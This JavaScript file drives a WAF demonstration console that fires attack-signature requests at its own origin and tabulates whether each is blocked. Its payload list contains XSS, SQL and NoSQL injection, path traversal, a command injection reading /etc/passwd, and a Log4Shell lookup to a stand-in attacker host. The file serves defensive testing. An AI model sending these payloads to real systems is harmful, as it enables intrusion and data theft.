// Security Testing Console — fires REAL malicious-looking requests at this origin so
// an inline WAF (AI-NGFW) can inspect, block, and record them. Shared by the
// homepage modal (index.html) and the standalone page (/console.html).
// Some payloads are URL-encoded so they arrive as attack signatures rather than
// being sanitised before the WAF sees them.

(() => {
  'use strict';

  const ATTACKS = [
    { label: 'Reflected XSS', path: '/api/search?q=' + encodeURIComponent('<script>alert(document.domain)</script>') },
    { label: 'SQL injection', path: '/api/users?q=' + encodeURIComponent("' OR '1'='1") },
    { label: 'Command injection', path: '/api/diagnostics?host=' + encodeURIComponent('127.0.0.1; cat /etc/passwd') },
    { label: 'Path traversal', path: '/api/search?q=' + encodeURIComponent('../../../../etc/passwd') },
    { label: 'SSTI', path: '/api/search?q=' + encodeURIComponent('{{7*7}}') },
    { label: 'Log4Shell JNDI', path: '/api/search?q=' + encodeURIComponent('${jndi:ldap://attacker.example/a}') },
    { label: 'NoSQL injection', path: '/api/users?username' + encodeURIComponent('[$ne]') + '=x' },
    { label: 'Recon: .git config', path: '/.git/config' },
    { label: 'Open redirect', path: '/api/redirect?url=' + encodeURIComponent('https://evil.example') },
    { label: 'XSS: img onerror', path: '/api/search?q=' + encodeURIComponent('<img src=x onerror=alert(1)>') }
  ];

  let attackRunning = false;

  async function fireAttack(attack) {
    const started = performance.now();
    try {
      const res = await fetch(attack.path, { cache: 'no-store', redirect: 'manual' });
      const ms = Math.round(performance.now() - started);
      const wafBlocked = res.headers.get('x-ai-ngfw-blocked') === 'true';
      const eventId = res.headers.get('x-ai-ngfw-event-id') || '';
      const retryAfter = res.headers.get('retry-after') || '';
      let status = String(res.status);
      if (res.type === 'opaqueredirect') status = '302';
      let verdict;
      let cls;
      if (res.status === 429) {
        verdict = 'cooldown active' + (retryAfter ? ' · retry in ' + retryAfter + 's' : '');
        cls = 'limited';
      } else if (wafBlocked || res.status === 403) {
        verdict = 'blocked by WAF';
        cls = 'blocked';
      } else if (status === '302') {
        verdict = 'reached app (redirect)';
        cls = 'ok';
      } else {
        verdict = 'reached app (allowed)';
        cls = 'ok';
      }
      return { status, ms, verdict, cls, eventId };
    } catch (err) {
      return { status: 'ERR', ms: 0, verdict: 'failed: ' + err.message, cls: 'err', eventId: '' };
    }
  }

  function sleep(ms) {
    return new Promise((resolve) => {
      const start = Date.now();
      const id = setInterval(() => {
        if (Date.now() - start >= ms) { clearInterval(id); resolve(); }
      }, 40);
    });
  }

  async function runAttackDemo(count) {
    if (attackRunning) return;
    const out = document.querySelector('#out-attack');
    const summary = document.querySelector('#attack-summary');
    const burstBtn = document.querySelector('#btn-attack-burst');
    const allBtn = document.querySelector('#btn-attack-all');
    if (!out) return;

    attackRunning = true;
    const buttons = [burstBtn, allBtn].filter(Boolean);
    buttons.forEach((b) => { b.disabled = true; });

    const list = ATTACKS.slice(0, count);
    out.innerHTML = '<div class="attack-row head"><span>Attack</span><span>Status</span><span>Time</span><span>Verdict</span><span>WAF event ID</span></div>';
    if (summary) summary.textContent = 'sending ' + list.length + ' real attack requests…';

    let blocked = 0;
    let allowed = 0;
    let limited = 0;

    for (const attack of list) {
      const r = await fireAttack(attack);
      if (r.cls === 'blocked') blocked++;
      else if (r.cls === 'limited') limited++;
      else if (r.cls === 'ok') allowed++;

      const row = document.createElement('div');
      row.className = 'attack-row';
      const cell = (text, cls) => {
        const span = document.createElement('span');
        if (cls) span.className = cls;
        span.textContent = text;
        return span;
      };
      const first = cell(attack.label);
      first.title = attack.path;
      row.append(
        first,
        cell(r.status, r.cls),
        cell(r.ms + ' ms'),
        cell(r.verdict, r.cls),
        cell(r.eventId || '—', 'evt')
      );
      out.appendChild(row);
      await sleep(250);
    }

    if (summary) summary.textContent = `${blocked} blocked · ${limited} rate-limited · ${allowed} reached origin`;
    attackRunning = false;
    buttons.forEach((b) => { b.disabled = false; });
  }

  const burstBtn = document.querySelector('#btn-attack-burst');
  const allBtn = document.querySelector('#btn-attack-all');
  if (burstBtn) burstBtn.addEventListener('click', () => runAttackDemo(3));
  if (allBtn) allBtn.addEventListener('click', () => runAttackDemo(ATTACKS.length));
})();
